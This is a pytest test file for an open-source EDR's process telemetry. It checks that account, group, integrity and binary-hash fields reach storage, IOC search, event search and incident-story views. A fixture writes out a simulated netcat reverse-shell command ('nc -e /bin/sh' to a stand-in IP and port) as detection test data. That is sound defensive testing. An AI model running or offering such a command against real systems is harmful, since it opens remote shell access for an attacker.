"""Detailed processes (docs/features/processos-detalhados.md): the account, group, integrity and binary hash of each
exec reach ev_process (ClickHouse 0015), the IOC index, the Busca, the data lake catalog and the incident story, and an
agent that does not send them keeps working with the "não informado" defaults."""

import json
import time

import pytest

from openedr import clickhouse, datalake_library, livediscover
from tests import agent_rows as ar
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user
from tests.test_incident_story import BOOT, G_BASH, G_NC, G_SSHD, LINEAGE

UNKNOWN = 4294967295
SHA_BASH = "ab" * 32
SHA_NC = "0f" * 32
SHA_WIN = "c3" * 32
G_LS = f"{BOOT}:310:960"


def _post(gw, device, items, batch_id=1):
    body, headers = feed_request(device, items, batch_id=batch_id)
    r = gw.post(f"/devices/{device['device_id']}/feeds/x", content=body, headers=headers)
    assert r.status_code == 202, r.text


def _detailed(row, **columns):
    row["columns"].update({k: str(v) for k, v in columns.items()})
    return row


@pytest.fixture
def org(api, gw):
    tenant = make_tenant()
    _, analyst = make_user(tenant, "analyst")
    device = enroll(gw, make_enrollment_token(tenant))
    return {"tenant": tenant, "device": device, "analyst": login(api, analyst)}


def _rows(device_id):
    result = clickhouse.client().query(
        "SELECT pid, uid, gid, euid, egid, username, groupname, user_sid, integrity, sha256 "
        "FROM ev_process FINAL WHERE device_id = {d:String} ORDER BY pid",
        parameters={"d": device_id},
    )
    return {r[0]: dict(zip(result.column_names, r, strict=True)) for r in result.result_rows}


def test_the_views_keep_the_account_group_integrity_and_only_real_digests(api, gw, org):
    now = int(time.time())
    _post(
        gw,
        org["device"],
        [
            # Linux, detailed agent: setgid binary (egid differs), digest in upper case (stored lower)
            _detailed(ar.process(10, 1, "/usr/bin/bash", "bash -l", now - 30, uid=1000),
                      gid=1000, euid=1000, egid=42, username="ana", groupname="ana", sha256=SHA_BASH.upper()),
            # a value that is not a digest never reaches the column or the IOC index
            _detailed(ar.process(11, 10, "/usr/bin/id", "id", now - 29, uid=1000), sha256="not-a-digest"),
            # an agent from before: nothing new, the defaults say "não informado"
            ar.process(12, 10, "/usr/bin/ls", "ls", now - 28, uid=1000),
            # Windows start row: the token's account is `user`, stored as username
            _detailed(ar.process(13, 4, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami", now - 27),
                      action="start", user="CORP\\ana", user_sid="S-1-5-21-1-2-3-1001", integrity="High",
                      sha256=SHA_WIN),
        ],
    )  # fmt: skip
    rows = _rows(org["device"]["device_id"])
    assert rows[10] == {
        "pid": 10, "uid": 1000, "gid": 1000, "euid": 1000, "egid": 42, "username": "ana", "groupname": "ana",
        "user_sid": "", "integrity": "", "sha256": SHA_BASH,
    }  # fmt: skip
    assert rows[11]["sha256"] == ""
    assert (rows[12]["gid"], rows[12]["egid"], rows[12]["username"], rows[12]["sha256"]) == (UNKNOWN, UNKNOWN, "", "")
    assert (rows[13]["username"], rows[13]["user_sid"], rows[13]["integrity"], rows[13]["sha256"]) == (
        "CORP\\ana", "S-1-5-21-1-2-3-1001", "high", SHA_WIN,
    )  # fmt: skip

    t = org["analyst"]
    # the exec's digest is an indicator: a hunt finds the hosts that ran the file, not only where it was detected
    r = api.get("/api/search/ioc", params={"type": "sha256", "value": SHA_BASH.upper()}, headers=auth(t))
    assert r.status_code == 200, r.text
    assert {(h["feed"], h["hits"]) for h in r.json()["hits"]} == {("process_events", 1)}
    r = api.get("/api/search/ioc", params={"type": "sha256", "value": "no" * 32}, headers=auth(t))
    assert r.status_code in (200, 400)
    assert r.status_code == 400 or r.json()["hits"] == []

    def search(**body):
        r = api.post("/api/search/events", json={"feed": "process_events", **body}, headers=auth(t))
        assert r.status_code == 200, r.text
        return r.json()["items"]

    by_hash = search(filters=[{"field": "sha256", "op": "eq", "value": SHA_WIN}])
    assert [i["columns"]["pid"] for i in by_hash] == ["13"]
    assert by_hash[0]["columns"]["integrity"] == "high" and by_hash[0]["columns"]["username"] == "CORP\\ana"
    by_group = search(filters=[{"field": "egid", "op": "eq", "value": 42}])
    assert [i["columns"]["pid"] for i in by_group] == ["10"]
    by_user = search(filters=[{"field": "username", "op": "eq", "value": "ana"}])
    assert [i["columns"]["pid"] for i in by_user] == ["10"]


def test_the_data_lake_catalog_finds_the_executions_of_a_hash(api, gw, org):
    entries = {e["id"]: e for e in datalake_library.library()["searches"]}
    entry = entries["proc_executions_of_sha256"]
    assert entry["definition"]["feed"] == "process_events"
    assert {"username", "groupname", "integrity", "sha256"} <= set(entry["definition"]["columns"])
    for sid in ("proc_executions_of_program", "proc_executions_under_path", "proc_children_of_process"):
        assert {"username", "sha256"} <= set(entries[sid]["definition"]["columns"]), sid


def _story_scene(gw, org):
    """bash (detailed exec, digest cached) started nc (the detection, digest from the alert) and ls (detailed)."""
    now = int(time.time())
    nc_detection = ar.detection("pd-nc", 300, exe="/usr/bin/nc", sha256=SHA_NC, ts=now - 45)
    nc_detection["columns"].update(
        ppid="200", parent_exe="/usr/bin/bash", process_guid=G_NC, parent_guid=G_BASH, lineage=json.dumps(LINEAGE),
        context_source="engine",
    )  # fmt: skip
    _post(
        gw,
        org["device"],
        [
            _detailed(ar.process(200, 100, "/usr/bin/bash", "bash -i", now - 60, uid=1000, guid=G_BASH,
                                 parent_guid=G_SSHD),
                      gid=1000, username="ana", groupname="devs", sha256=SHA_BASH),
            ar.process(300, 200, "/usr/bin/nc", "nc -e /bin/sh 10.9.9.9 4444", now - 50, guid=G_NC, parent_guid=G_BASH),
            _detailed(ar.process(310, 200, "/usr/bin/ls", "ls -la /tmp", now - 48, uid=1000, guid=G_LS,
                                 parent_guid=G_BASH),
                      username="ana", groupname="devs", sha256="12" * 32),
            nc_detection,
        ],
    )  # fmt: skip


def test_the_story_shows_each_process_account_group_and_hash_from_its_own_exec(api, gw, org):
    _story_scene(gw, org)
    t = org["analyst"]
    r = api.get("/api/alerts", params={"status": ""}, headers=auth(t))
    alert_id = {a["external_id"]: a for a in r.json()["items"]}["pd-nc"]["id"]
    r = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t))
    assert r.status_code == 200, r.text
    nodes = {n["guid"]: n for n in r.json()["nodes"]}
    bash = nodes[G_BASH]
    assert (bash["user"], bash["groupname"], bash["sha256"], bash["uid"]) == ("ana", "devs", SHA_BASH, "1000")
    # without a detection or observation of bash, the prevalence counts the exec's own digest (IOC index)
    assert bash["prevalence"]["sha256"] == {"value": SHA_BASH, "hosts": 1, "occurrences": 1}
    # nc's exec carries no digest: the detection's does
    assert nodes[G_NC]["sha256"] == "" and nodes[G_NC]["prevalence"]["sha256"]["value"] == SHA_NC
    # a sibling (another child of an ancestor) is read by the aggregate query and carries the same detail
    ls = nodes[G_LS]
    assert ls["relation"] == "sibling" and (ls["user"], ls["groupname"], ls["sha256"]) == ("ana", "devs", "12" * 32)
    assert {"groupname", "user_sid", "integrity", "sha256"} <= set(bash)


def test_the_live_discover_libraries_have_the_detailed_process_queries():
    linux = {q["id"]: q for q in livediscover.library("linux")["queries"]}
    detail = linux["hunt:running_processes_detail"]
    assert {"hash", "processes", "users", "groups"} <= set(detail["tables"])
    for column in ("parent_name", "username", "groupname", "euid", "egid", "sha1", "sha256", "start_ticks"):
        assert column in detail["sql"], column
    assert "hash" in linux["hunt:process_exec_with_hashes"]["tables"]
    windows = {q["id"]: q for q in livediscover.library("windows")["queries"]}
    win = windows["windows:processes_detail"]
    assert set(win["tables"]) == {"processes", "process_hashes"}
    # it compiles against the Windows schema, which has the new columns and table
    final, _ = livediscover.substitute(
        win["sql"], [livediscover.VariableDef(**v) for v in win["variables"]], {"process": "", "user": ""}
    )
    assert set(livediscover.lint(final, "windows").tables) == {"processes", "process_hashes"}
    # the snapshot of every agent stays as it was
    assert windows["windows:processes"]["sql"].startswith("SELECT pid,parent,name,path,threads FROM processes")
